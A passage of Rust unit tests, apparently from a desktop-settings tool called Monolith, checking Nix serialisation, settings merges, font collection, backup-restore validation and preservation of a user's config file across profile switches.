        let v = json!({ "theme": { "style": "frame", "opacity": 0.85, "n": 3, "on": true }, "with": [1, "a\"b"], "odd key": null, "p": "${x}\\y", "e": [], "o": {} });
        let t = nix_value(&v, 1);
        assert!(t.contains("style = \"frame\";"));
        assert!(t.contains("opacity = 0.85;"));
        assert!(t.contains("\"with\" = ["));
        assert!(t.contains("\"a\\\"b\""));
        assert!(t.contains("\"odd key\" = null;"));
        assert!(t.contains("p = \"\\${x}\\\\y\";"));
        assert!(t.contains("e = [ ];") && t.contains("o = { };"));
        // (a whole float stays a float in Nix: written with ".0")
        assert_eq!(nix_value(&json!(2.0), 1), "2.0");
        assert!(nix_value(&json!(1e300), 1).ends_with(".0"));
    }
}

#[cfg(test)]
mod full_tests {
    use super::*;

    /// Bedrock's settings come back from a full profile, but the screens stay as they are now
    #[test]
    fn bedrock_keeps_this_pcs_screens() {
        let from = "# mine\n[general]\nmode = \"tiling\"\n\n[output.DP-1]\nposition = [0, 0]\n\n[keybinds]\n\"Super+Q\" = \"close\"\n";
        let now = "[general]\nmode = \"scrolling\"\n\n[output.DP-1]\nposition = [0, 1080]\n\n[output.HDMI-A-1]\nenabled = false\n";
        let out = bedrock_merged(from, now);
        assert!(out.contains("mode = \"tiling\""));
        assert!(out.contains("\"Super+Q\" = \"close\""));
        assert!(out.contains("position = [0, 1080]"));
        assert!(!out.contains("position = [0, 0]"));
        assert!(out.contains("[output.HDMI-A-1]"));
        assert!(out.starts_with("# mine\n"));
    }

    /// every font a profile names, once each
    #[test]
    fn fonts_named_in_a_profile() {
        let v = json!({ "theme": { "font": "Inter" }, "bar": { "ws": { "font": "Fira Sans" } }, "widgets": [{ "o": { "font": "Inter" } }, { "o": { "clockFont": "Lobster" } }], "x": { "font": "" } });
        let mut f = Vec::new();
        fonts_in(&v, &mut f);
        f.sort();
        assert_eq!(f, vec!["Fira Sans", "Inter", "Lobster"]);
    }

    /// a restore takes Monolith's settings only: {} or someone else's JSON is refused (#21)
    #[test]
    fn restore_refuses_what_isnt_monolith() {
        assert!(restorable(&json!({})).is_err());
        assert!(restorable(&json!({ "name": "x", "version": 2 })).is_err());
        assert!(restorable(&json!({ "data": {} })).is_err());
        assert!(restorable(&json!([1, 2])).is_err());
        let (d, mine) = restorable(&json!({ "theme": { "style": "aero" } })).unwrap();
        assert!(mine && d["theme"]["style"] == "aero");
        let (_, mine) = restorable(&json!({ "name": "Gaming", "data": { "bar": {} } })).unwrap();
        assert!(!mine);
        let (_, mine) = restorable(&json!({ "monolith": "backup", "data": { "bar": {} } })).unwrap();
        assert!(mine);
    }
}

#[cfg(test)]
mod kept_before {
    /// from one profile to another and on: your own file is still there, whatever the copies are called
    #[test]
    fn two_profiles_in_a_row_keep_yours() {
        use std::os::unix::fs::PermissionsExt;
        let d = std::env::temp_dir().join(format!("monolith-prof-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let f = d.join("keys.kdl");
        std::fs::write(&f, "mine").unwrap();
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o644)).unwrap();
        for (now, new) in [("mine", "one"), ("one", "two"), ("two", "one"), ("one", "two")] {
            assert!(super::keep_before(&f, now) && super::put_back(&f, new));
        }
        let all: Vec<String> = std::fs::read_dir(&d).unwrap().flatten().map(|e| std::fs::read_to_string(e.path()).unwrap()).collect();
        assert!(all.iter().any(|t| t == "mine"), "{all:?}");
        assert_eq!(std::fs::metadata(&f).unwrap().permissions().mode() & 0o777, 0o644);
        let _ = std::fs::remove_dir_all(&d);
    }
}
